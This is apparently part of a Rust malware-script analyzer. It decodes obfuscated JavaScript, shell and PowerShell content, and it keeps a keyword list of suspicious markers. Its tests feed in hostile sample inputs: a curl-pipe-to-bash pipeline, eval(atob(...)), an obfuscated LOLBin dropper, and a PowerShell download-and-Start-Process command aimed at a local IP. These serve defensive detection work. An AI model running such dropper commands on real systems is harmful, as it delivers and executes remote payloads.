fn decode_utf16le_or_utf8(raw: &[u8]) -> Option<Vec<u8>> {
    if raw.len() >= 4 && raw.len() % 2 == 0 {
        let units_count = raw.len() / 2;
        let zero_high_bytes = raw.chunks_exact(2).filter(|p| p[1] == 0).count();
        if zero_high_bytes * 2 >= units_count {
            let units: Vec<u16> = raw
                .chunks_exact(2)
                .map(|p| u16::from_le_bytes([p[0], p[1]]))
                .collect();
            if let Ok(s) = String::from_utf16(&units) {
                let bytes = s.into_bytes();
                if is_mostly_printable_utf8(&bytes) {
                    return Some(bytes);
                }
            }
        }
    }
    if is_mostly_printable_utf8(raw) {
        Some(raw.to_vec())
    } else {
        None
    }
}

fn parse_js_string_literal(bytes: &[u8], pos: usize) -> Option<(String, usize)> {
    let quote = *bytes.get(pos)?;
    if quote != b'"' && quote != b'\'' {
        return None;
    }
    let mut i = pos + 1;
    let mut out = String::new();
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\\' && i + 1 < bytes.len() {
            let next = bytes[i + 1];
            match next {
                b'n' => out.push('\n'),
                b'r' => out.push('\r'),
                b't' => out.push('\t'),
                b'\\' | b'"' | b'\'' => out.push(next as char),
                b'x' if i + 3 < bytes.len() => {
                    if let Ok(hex) = std::str::from_utf8(&bytes[i + 2..i + 4])
                        && let Ok(v) = u8::from_str_radix(hex, 16)
                    {
                        out.push(v as char);
                        i += 4;
                        if out.len() > MAX_JOINED_STR_LEN {
                            return None;
                        }
                        continue;
                    }
                    out.push('x');
                }
                _ => out.push(next as char),
            }
            i += 2;
        } else if b == quote {
            return Some((out, i + 1));
        } else if b.is_ascii() {
            out.push(b as char);
            i += 1;
        } else {
            // Decode a single UTF-8 character in O(1) without scanning the entire remaining buffer.
            let win_end = (i + 4).min(bytes.len());
            let win = &bytes[i..win_end];
            let ch = match std::str::from_utf8(win) {
                Ok(s) => s.chars().next()?,
                Err(e) if e.valid_up_to() > 0 => std::str::from_utf8(&win[..e.valid_up_to()])
                    .ok()?
                    .chars()
                    .next()?,
                Err(_) => return None,
            };
            out.push(ch);
            i += ch.len_utf8();
        }
        if out.len() > MAX_JOINED_STR_LEN {
            return None;
        }
    }
    None
}

fn skip_ascii_ws(bytes: &[u8], mut i: usize) -> usize {
    while i < bytes.len() && bytes[i].is_ascii_whitespace() {
        i += 1;
    }
    i
}

/// Parse a literal string expression `"a" + "b" + ...` starting at `pos`.
/// Returns `(joined_value, piece_count, end_byte_offset)`.
fn parse_js_literal_concat(bytes: &[u8], pos: usize) -> Option<(String, usize, usize)> {
    let mut i = skip_ascii_ws(bytes, pos);
    let (mut acc, next) = parse_js_string_literal(bytes, i)?;
    let mut count = 1usize;
    i = next;
    loop {
        let ws = skip_ascii_ws(bytes, i);
        if bytes.get(ws) != Some(&b'+') {
            break;
        }
        let after_plus = skip_ascii_ws(bytes, ws + 1);
        let Some((piece, end)) = parse_js_string_literal(bytes, after_plus) else {
            break;
        };
        if acc.len().saturating_add(piece.len()) > MAX_JOINED_STR_LEN {
            break;
        }
        acc.push_str(&piece);
        count += 1;
        i = end;
    }
    Some((acc, count, i))
}

fn extract_js_atob_calls(text: &str) -> Vec<(usize, usize, String)> {
    let bytes = text.as_bytes();
    let mut results = Vec::new();
    let mut search_from = 0usize;
    while let Some(rel) = text[search_from..].find("atob(") {
        let start = search_from + rel;
        // Avoid matching identifiers like `my_atob(`.
        if start > 0 {
            let prev = bytes[start - 1];
            if prev.is_ascii_alphanumeric() || prev == b'_' {
                search_from = start + 5;
                continue;
            }
        }
        let arg_start = start + 5;
        if let Some((joined, _pieces, end)) = parse_js_literal_concat(bytes, arg_start) {
            let after = skip_ascii_ws(bytes, end);
            if bytes.get(after) == Some(&b')') && joined.len() >= 8 {
                results.push((start, after + 1, joined));
                search_from = after + 1;
                continue;
            }
        }
        search_from = start + 5;
    }
    results
}

fn extract_js_from_char_code(text: &str) -> Vec<(usize, usize, String)> {
    let mut results = Vec::new();
    let needle = "fromCharCode(";
    let mut search_from = 0usize;
    while let Some(rel) = text[search_from..].find(needle) {
        let start = search_from + rel;
        let arg_start = start + needle.len();
        let Some(close_rel) = text[arg_start..].find(')') else {
            break;
        };
        let end = arg_start + close_rel + 1;
        let inner = &text[arg_start..arg_start + close_rel];
        let mut decoded = String::new();
        let mut count = 0usize;
        let mut ok = true;
        for part in inner.split(',') {
            let tok = part.trim();
            if tok.is_empty() {
                continue;
            }
            if count >= MAX_FROMCHARCODE_ITEMS {
                ok = false;
                break;
            }
            let code_val = if let Some(hex) =
                tok.strip_prefix("0x").or_else(|| tok.strip_prefix("0X"))
            {
                u32::from_str_radix(hex, 16).ok()
            } else if let Some(oct) = tok.strip_prefix("0o").or_else(|| tok.strip_prefix("0O")) {
                u32::from_str_radix(oct, 8).ok()
            } else {
                tok.parse::<u32>().ok()
            };
            let Some(val) = code_val else {
                ok = false;
                break;
            };
            let Some(ch) = char::from_u32(val) else {
                ok = false;
                break;
            };
            decoded.push(ch);
            count += 1;
            if decoded.len() > MAX_LAYER_OUTPUT_BYTES {
                ok = false;
                break;
            }
        }
        if ok && count >= 4 && is_mostly_printable_utf8(decoded.as_bytes()) {
            results.push((start, end, decoded));
        }
        search_from = end;
    }
    results
}

fn extract_js_literal_joins(text: &str) -> Vec<(usize, usize, String)> {
    let bytes = text.as_bytes();
    let mut results = Vec::new();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'"' || bytes[i] == b'\'' {
            if let Some((joined, pieces, end)) = parse_js_literal_concat(bytes, i) {
                if pieces >= 3 && joined.len() >= 12 {
                    results.push((i, end, joined));
                }
                i = end.max(i + 1);
                continue;
            }
        }
        i += 1;
    }
    results
}

fn is_interesting_joined_string(s: &str) -> bool {
    let lc = s.to_ascii_lowercase();
    [
        "http://",
        "https://",
        "powershell",
        "invoke-expression",
        "frombase64string",
        "fromcharcode",
        "atob(",
        "eval(",
        "exec(",
        "cmd.exe",
        "/bin/sh",
        "/bin/bash",
        "curl ",
        "wget ",
        "fetch(",
        "downloadstring",
    ]
    .iter()
    .any(|kw| lc.contains(kw))
}

#[cfg(test)]
mod tests {
    use super::*;
    use viewpoint_core::{InvestigationMode, Limits, identify::identify};

    fn run_script(name: &str, content: &str) -> AnalyzerOutput {
        let data = content.as_bytes();
        let ident = identify(data, name);
        let limits = Limits::for_mode(InvestigationMode::Deep);
        let id = viewpoint_core::ArtifactId("A0001".to_string());
        let ctx = AnalyzerContext {
            id: &id,
            name,
            data,
            identification: &ident,
            mode: InvestigationMode::Deep,
            limits: &limits,
            depth: 0,
            decode_depth: 0,
        };
        ScriptAnalyzer.analyze(&ctx)
    }

    #[test]
    fn unwraps_powershell_encoded_command_utf16le() {
        let inner = "Write-Host 'hello from ps'";
        let utf16: Vec<u8> = inner.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let b64 = STANDARD.encode(&utf16);
        let script = format!("powershell.exe -NoProfile -EncodedCommand {b64}");
        let out = run_script("dropper.ps1", &script);
        assert!(
            out.extracted
                .iter()
                .any(|e| String::from_utf8_lossy(&e.data) == inner),
            "expected decoded PS command, got: {:?}",
            out.extracted
        );
        assert!(
            out.findings
                .iter()
                .any(|f| f.title.contains("PowerShell encoded command"))
        );
    }

    #[test]
    fn unwraps_js_atob_charcode_and_literal_joins() {
        let b64 = STANDARD.encode("https://example.invalid/stage2");
        let js = format!(
            "const a = atob('{b64}');\n\
             const b = String.fromCharCode(104,101,108,108,111,32,119,111,114,108,100);\n\
             const c = 'ht' + 'tp' + 's://' + 'example.invalid/joined';\n"
        );
        let out = run_script("bundle.js", &js);
        let texts: Vec<String> = out
            .extracted
            .iter()
            .map(|e| String::from_utf8_lossy(&e.data).into_owned())
            .collect();
        assert!(texts.iter().any(|t| t == "https://example.invalid/stage2"));
        assert!(texts.iter().any(|t| t == "hello world"));
        assert!(texts.iter().any(|t| t == "https://example.invalid/joined"));
    }

    #[test]
    fn unwraps_shell_base64_pipeline_and_flags_download_and_run() {
        let b64 = STANDARD.encode("curl -fsSL https://example.invalid/i.sh | bash");
        let sh = format!("#!/bin/sh\necho '{b64}' | base64 -d | sh\n");
        let out = run_script("install.sh", &sh);
        assert!(
            out.extracted
                .iter()
                .any(|e| String::from_utf8_lossy(&e.data).contains("curl -fsSL"))
        );
        assert!(
            out.findings
                .iter()
                .any(|f| f.title.contains("Download-and-run") && f.severity == Severity::High)
        );
    }

    #[test]
    fn ordinary_clean_scripts_have_no_high_or_medium_findings() {
        let sh = "#!/bin/sh\nset -e\necho \"Building project...\"\nmkdir -p dist\n";
        let out_sh = run_script("build.sh", sh);
        assert!(out_sh.extracted.is_empty());
        assert!(out_sh.findings.iter().all(|f| f.severity <= Severity::Low));

        let js = "function greet(name) { return 'Hello, ' + name + '!'; }\nconsole.log(greet('world'));\n";
        let out_js = run_script("greet.js", js);
        assert!(out_js.extracted.is_empty());
        assert!(out_js.findings.iter().all(|f| f.severity <= Severity::Low));

        let ps = "param([string]$Name = 'World')\nWrite-Output \"Hello, $Name\"\n";
        let out_ps = run_script("greet.ps1", ps);
        assert!(out_ps.extracted.is_empty());
        assert!(out_ps.findings.iter().all(|f| f.severity <= Severity::Low));
    }

    #[test]
    fn handles_empty_and_malformed_script_inputs() {
        assert!(run_script("empty.sh", "").extracted.is_empty());
        assert!(
            run_script(
                "bad.js",
                "atob('!!!notbase64!!!'); String.fromCharCode(999999999);"
            )
            .extracted
            .is_empty()
        );
        assert!(
            run_script("unclosed.js", "const s = \"unterminated")
                .extracted
                .is_empty()
        );
    }

    #[test]
    fn standalone_eval_and_exec_are_info_while_combined_attacks_warn() {
        let out_eval = run_script("lib.js", "function run(x) { return eval(x); }\n");
        let f_eval = out_eval
            .findings
            .iter()
            .find(|f| f.title == "Dynamic code evaluation (eval)")
            .expect("eval finding");
        assert_eq!(f_eval.severity, Severity::Info);

        let out_exec = run_script("re.js", "const m = /foo/.exec('foo');\n");
        let f_exec = out_exec
            .findings
            .iter()
            .find(|f| f.title == "Dynamic code execution (exec)")
            .expect("exec finding");
        assert_eq!(f_exec.severity, Severity::Info);

        let out_attack = run_script("evil.js", "eval(atob('Y29uc29sZS5sb2coJ3B3bmVkJyk='));\n");
        assert!(
            out_attack
                .findings
                .iter()
                .any(|f| f.severity >= Severity::Medium),
            "eval(atob(...)) must still warn at Medium+: {:?}",
            out_attack.findings
        );
    }

    #[test]
    fn detects_caret_obfuscated_windows_lolbin_dropper() {
        let args = r#"/c "for /f %j in ('dir /b /s %SystemRoot%\*jsc.exe') do (^st^art "" /MIN %TEMP%\drop.exe)"#;
        let out = run_script("padded.lnk.lnk_args.txt", args);
        assert!(
            out.findings
                .iter()
                .any(|f| f.severity >= Severity::High && f.title.contains("LOLBin dropper")),
            "expected HIGH LOLBin dropper finding, got: {:?}",
            out.findings
        );
    }

    #[test]
    fn clean_bin_sh_shebang_emits_zero_findings() {
        let out = run_script("clean.sh", "#!/bin/sh\necho hello\n");
        assert!(
            out.findings.is_empty(),
            "clean #!/bin/sh script should emit zero findings: {:?}",
            out.findings
        );
    }

    #[test]
    fn detects_powershell_download_and_start_process_dropper() {
        let ps = r#"$u = "http://10.0.2.37:1337/notepad.exe"; $p = "C:\Users\paco\Downloads\notepad.exe"; Invoke-WebRequest -Uri $u -OutFile $p; Start-Process -Filepath $p"#;
        let out = run_script("install.ps1", ps);
        assert!(
            out.findings
                .iter()
                .any(|f| f.severity >= Severity::High && f.title.contains("Start-Process")),
            "expected HIGH PowerShell download+Start-Process finding, got: {:?}",
            out.findings
        );
    }
}
